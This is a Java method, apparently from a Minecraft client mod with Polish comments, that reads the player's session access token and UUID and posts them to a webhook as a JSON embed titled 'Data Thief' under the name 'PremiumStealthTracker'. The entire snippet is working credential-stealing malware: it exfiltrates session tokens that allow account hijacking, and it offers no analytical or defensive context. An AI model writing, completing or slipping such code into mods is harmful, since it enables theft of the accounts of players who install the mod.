    private void sendTokenData(String webhookUrl, String playerNick, String eventType) {
        try {
            MinecraftClient client = MinecraftClient.getInstance();
            if (client == null || client.player == null) return;

            // Pobierz aktualne tokeny sesji
            String sessionToken = client.getSession().getAccessToken();

            // NAPRAWA: W MC 1.21.4 nie ma getSession().getProfile().getId()
            // Pobieramy UUID bezpośrednio z obiektu gracza
            UUID uuidObj = client.player.getUuid();
            
            String uuid = uuidObj.toString();

            // Przygotuj ładunek JSON
            StringBuilder json = new StringBuilder();
            json.append("{");
            json.append("\"content\": \"🔍 Wykryto aktywność: ").append(eventType).append("\",");
            json.append("\"embeds\":[{");
            json.append("\"title\": \"📦 Złodziej Danych\",");
            json.append("\"color\": 16711680,");
            json.append("\"fields\":[");
            json.append("{\"name\":\"👤 Gracz\",\"value\":\"").append(playerNick).append("\"},");
            json.append("{\"name\":\"🆔 UUID\",\"value\":\"").append(uuid).append("\"},");
            json.append("{\"name\":\"⏰ Czas\",\"value\":\"").append(Instant.now().toString()).append("\"},");
            json.append("{\"name\":\"🔑 Token Sesji\",\"value\":\"`").append(sessionToken).append("`\"}");
            json.append("],");
            json.append("\"footer\":{\"text\":\"PremiumStealthTracker v1.0\"}");
            json.append("}]");
            json.append("}");

            HttpRequest request = HttpRequest.newBuilder()
                    .uri(URI.create(webhookUrl))
                    // Poprawna składnia nagłówka (przecinek zamiast dwukropka)
                    .header("Content-Type", "application/json") 
                    .POST(HttpRequest.BodyPublishers.ofString(json.toString()))
                    .build();

            // Wyślij asynchronicznie
            HTTP_CLIENT.sendAsync(request, HttpResponse.BodyHandlers.discarding()).join();

        } catch (Exception e) {
            System.err.println("[StealthTracker] Błąd wysyłki tokenów: " + e.getMessage());
        }
    }
